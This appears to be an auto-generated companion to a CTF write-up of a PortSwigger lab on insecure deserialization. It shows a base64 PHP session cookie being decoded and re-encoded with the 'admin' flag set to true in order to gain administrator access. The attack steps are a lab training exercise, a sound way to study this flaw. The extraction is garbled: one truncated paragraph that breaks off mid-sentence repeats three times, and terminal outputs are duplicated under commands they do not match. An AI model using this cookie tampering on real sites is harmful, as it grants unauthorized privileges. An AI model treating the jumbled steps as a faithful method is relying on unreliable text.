# Modifying serialized objects

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-14EFB8757935FF8E`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Insecure-Deserialization/Deserial-1/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Insecure-Deserialization/Deserial-1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Modifying serialized objects! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Modifying serialized objects! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Modifying serialized objects and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, a new session cookie has been set: URL decoded: As you can see, the last character is =, which is a padding character in base64! Let's base64 decode that: As you can see, the decoded base64 string is a serialized PHP object! Let's break it down: O:4:"User" means there is an User object, and it's length is 4 characters long 2 means there are 2 attributes: s:8:"username" means the first attribute is called username, and

Documented artifact:
Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czo1OiJhZG1pbiI7YjowO30=

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# php serialization.php
[+] Serialized: 
object(__PHP_Incomplete_Class)#1 (3) {
  ["__PHP_Incomplete_Class_Name"]=>
  string(4) "User"
  ["username"]=>
  string(6) "wiener"
  ["admin"]=>
  bool(false)
}
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# php serialization.php 
[+] Serialized: 
object(__PHP_Incomplete_Class)#1 (3) {
  ["__PHP_Incomplete_Class_Name"]=>
  string(4) "User"
  ["username"]=>
  string(6) "wiener"
  ["admin"]=>
  bool(true)
}
[+] Base64 encoded: 
Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czo1OiJhZG1pbiI7YjoxO30=

### exploitation: Exploitation (command 2)

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, a new session cookie has been set: URL decoded: As you can see, the last character is =, which is a padding character in base64! Let's base64 decode that: As you can see, the decoded base64 string is a serialized PHP object! Let's break it down: O:4:"User" means there is an User object, and it's length is 4 characters long 2 means there are 2 attributes: s:8:"username" means the first attribute is called username, and

Documented artifact:
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# echo -n 'Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czo1OiJhZG1pbiI7YjowO30=' | base64 -d
O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:0;}

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# php serialization.php
[+] Serialized: 
object(__PHP_Incomplete_Class)#1 (3) {
  ["__PHP_Incomplete_Class_Name"]=>
  string(4) "User"
  ["username"]=>
  string(6) "wiener"
  ["admin"]=>
  bool(false)
}
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# php serialization.php 
[+] Serialized: 
object(__PHP_Incomplete_Class)#1 (3) {
  ["__PHP_Incomplete_Class_Name"]=>
  string(4) "User"
  ["username"]=>
  string(6) "wiener"
  ["admin"]=>
  bool(true)
}
[+] Base64 encoded: 
Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czo1OiJhZG1pbiI7YjoxO30=

### exploitation: Exploitation (command 3)

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, a new session cookie has been set: URL decoded: As you can see, the last character is =, which is a padding character in base64! Let's base64 decode that: As you can see, the decoded base64 string is a serialized PHP object! Let's break it down: O:4:"User" means there is an User object, and it's length is 4 characters long 2 means there are 2 attributes: s:8:"username" means the first attribute is called username, and

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# php serialization.php
[+] Serialized: 
object(__PHP_Incomplete_Class)#1 (3) {
  ["__PHP_Incomplete_Class_Name"]=>
  string(4) "User"
  ["username"]=>
  string(6) "wiener"
  ["admin"]=>
  bool(false)
}
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# php serialization.php 
[+] Serialized: 
object(__PHP_Incomplete_Class)#1 (3) {
  ["__PHP_Incomplete_Class_Name"]=>
  string(4) "User"
  ["username"]=>
  string(6) "wiener"
  ["admin"]=>
  bool(true)
}
[+] Base64 encoded: 
Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czo1OiJhZG1pbiI7YjoxO30=

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Insecure-Deserialization/Deserial-1/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Insecure-Deserialization/Deserial-1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
